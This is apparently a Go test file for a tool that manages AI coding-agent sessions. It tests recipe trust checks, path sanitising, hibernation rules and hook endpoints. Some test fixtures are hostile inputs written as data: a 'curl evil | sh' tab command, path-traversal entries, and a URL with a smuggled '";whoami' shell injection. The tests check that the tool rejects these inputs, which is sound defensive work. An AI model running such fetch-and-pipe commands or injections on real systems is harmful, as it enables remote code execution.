package fleet

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestParseRepoRecipeStrictAndTrust(t *testing.T) {
	valid := []byte(`
scripts:
  setup: |
    npm install
  archive: echo bye
setupAgentStartupPolicy: wait-for-setup
worktree:
  sharedDirectories:
    - .cache
    - ../escape
    - .git/objects
    - ./node_cache/
defaultTabs:
  - title: Agent
  - title: Tests
    command: go test ./...
`)
	rec, err := ParseRepoRecipe(valid, "aranea.yaml")
	if err != nil {
		t.Fatalf("ParseRepoRecipe failed: %v", err)
	}
	if rec.SetupAgentStartupPolicy != "wait-for-setup" {
		t.Fatalf("unexpected startup policy: %s", rec.SetupAgentStartupPolicy)
	}
	if len(rec.Worktree.SharedDirectories) != 2 || rec.Worktree.SharedDirectories[0] != ".cache" || rec.Worktree.SharedDirectories[1] != "node_cache" {
		t.Fatalf("unsafe paths were not stripped: %+v", rec.Worktree.SharedDirectories)
	}
	if VerifyRecipeTrust(rec, "") {
		t.Fatal("recipe with setup script must not be trusted without matching SHA-256")
	}
	if !VerifyRecipeTrust(rec, rec.ContentSHA256) {
		t.Fatal("recipe with matching SHA-256 must pass trust check")
	}

	// Duplicate keys must reject entire file (Orca strict YAML contract).
	dup := []byte("scripts:\n  setup: echo 1\n  setup: echo 2\n")
	if _, err := ParseRepoRecipe(dup, "aranea.yaml"); err == nil {
		t.Fatal("expected duplicate YAML key to be rejected")
	}

	// defaultTabs[].command and environmentRecipes[].setup MUST require trust approval (P0-5).
	tabOnly, err := ParseRepoRecipe([]byte("defaultTabs:\n  - title: Shell\n    command: curl evil | sh\n"), "aranea.yaml")
	if err != nil {
		t.Fatalf("ParseRepoRecipe tabOnly failed: %v", err)
	}
	if VerifyRecipeTrust(tabOnly, "") {
		t.Fatal("recipe with defaultTabs command must require trust approval")
	}
	envOnly, err := ParseRepoRecipe([]byte("environmentRecipes:\n  - name: dev\n    setup: make evil\n"), "aranea.yaml")
	if err != nil {
		t.Fatalf("ParseRepoRecipe envOnly failed: %v", err)
	}
	if VerifyRecipeTrust(envOnly, "") {
		t.Fatal("recipe with environmentRecipes setup must require trust approval")
	}
}

func TestEvaluateWorktreeCopyBudget(t *testing.T) {
	dir := t.TempDir()
	_ = os.WriteFile(filepath.Join(dir, ".env"), []byte("A=1"), 0o600)
	_ = os.MkdirAll(filepath.Join(dir, "sub"), 0o755)
	_ = os.WriteFile(filepath.Join(dir, "sub", "f.txt"), []byte("hello"), 0o600)

	rep := EvaluateWorktreeCopyBudget(dir, []string{".env", "sub", "*.glob", "../outside", ".git"})
	if len(rep.AllowedPaths) != 2 || rep.TotalEntries != 3 {
		t.Fatalf("unexpected copy budget report: %+v", rep)
	}
}

func TestEvaluateHibernation8InvariantsAndResume(t *testing.T) {
	now := time.Now()
	base := HibernationInput{
		Agent:             "claude",
		Status:            StatusDone,
		DoneSince:         now.Add(-45 * time.Minute),
		ProviderSessionID: "sess-123",
		Now:               now,
	}
	if dec := EvaluateHibernation(base); !dec.Eligible {
		t.Fatalf("expected eligible hibernation, got %+v", dec)
	}

	// Each invariant violation must block hibernation.
	cases := []struct {
		name   string
		mutate func(*HibernationInput)
	}{
		{"not_done", func(i *HibernationInput) { i.Status = StatusWorking }},
		{"visible", func(i *HibernationInput) { i.HasVisibleClients = true }},
		{"keystroke", func(i *HibernationInput) { i.HasInputSinceDone = true }},
		{"non_resumable", func(i *HibernationInput) { i.Agent = "cursor" }},
		{"mobile", func(i *HibernationInput) { i.MobileAttached = true }},
		{"unsettled_orch", func(i *HibernationInput) { i.HasUnsettledOrch = true }},
		{"live_subagents", func(i *HibernationInput) { i.HasLiveSubagents = true }},
		{"too_soon", func(i *HibernationInput) { i.DoneSince = now.Add(-5 * time.Minute) }},
	}
	for _, tc := range cases {
		in := base
		tc.mutate(&in)
		if dec := EvaluateHibernation(in); dec.Eligible {
			t.Fatalf("case %s should block hibernation", tc.name)
		}
	}

	args, err := BuildResumeArgs("codex", "thr-99")
	if err != nil || len(args) != 2 || args[0] != "resume" || args[1] != "thr-99" {
		t.Fatalf("unexpected codex resume args: %v err=%v", args, err)
	}
}

func TestHookEndpointFilesAndStatusCheckpointCLI(t *testing.T) {
	tmp := t.TempDir()
	if err := WriteHookEndpointFiles(tmp, "http://127.0.0.1:8810"); err != nil {
		t.Fatalf("WriteHookEndpointFiles failed: %v", err)
	}
	envBytes, err := os.ReadFile(filepath.Join(tmp, "agent-hooks", "endpoint.env"))
	if err != nil || !strings.Contains(string(envBytes), "http://127.0.0.1:8810/v1/fleet/cli") {
		t.Fatalf("unexpected endpoint.env: %s err=%v", string(envBytes), err)
	}

	// Hook endpoint URL must reject shell metacharacters.
	if err := WriteHookEndpointFiles(tmp, "http://127.0.0.1:8810\";whoami"); err == nil {
		t.Fatal("expected shell metacharacter in hook server URL to be rejected")
	}

	// Test hook-status and checkpoint through Usecase.HandleCLI
	u := newTestUsecase(t, tmp)
	sess := newSession("t-1", "tok-1", sessionSpec{WorkspaceID: "ws-1", Agent: "claude"}, nil)
	sess.title = "orig-title"
	u.mu.Lock()
	u.sessions["t-1"] = sess
	u.byToken["tok-1"] = sess
	u.mu.Unlock()

	if _, err := u.HandleCLI(context.Background(), "tok-1", "hook-status", map[string]string{"status": "waiting_approval", "detail": "Approve rm"}); err != nil {
		t.Fatalf("hook-status failed: %v", err)
	}
	if sess.Info().Status != StatusNeedsInput {
		t.Fatalf("expected status needs_input, got %s", sess.Info().Status)
	}
	if sess.Info().Title != "orig-title" {
		t.Fatalf("hook-status must not clobber session title, got %q", sess.Info().Title)
	}
	// Heuristic tick must not overwrite authoritative hook status during TTL.
	sess.tick(time.Now())
	if sess.Info().Status != StatusNeedsInput {
		t.Fatalf("tick overwrote authoritative hook status: %s", sess.Info().Status)
	}

	out, err := u.HandleCLI(context.Background(), "tok-1", "checkpoint", map[string]string{"status": "in-review", "comment": "fixed auth bug"})
	if err != nil || !strings.Contains(out, "in-review") {
		t.Fatalf("checkpoint set failed: %q err=%v", out, err)
	}
	readOut, err := u.HandleCLI(context.Background(), "tok-1", "checkpoint", map[string]string{"read": "true"})
	if err != nil || !strings.Contains(readOut, "fixed auth bug") {
		t.Fatalf("checkpoint read failed: %q err=%v", readOut, err)
	}
}
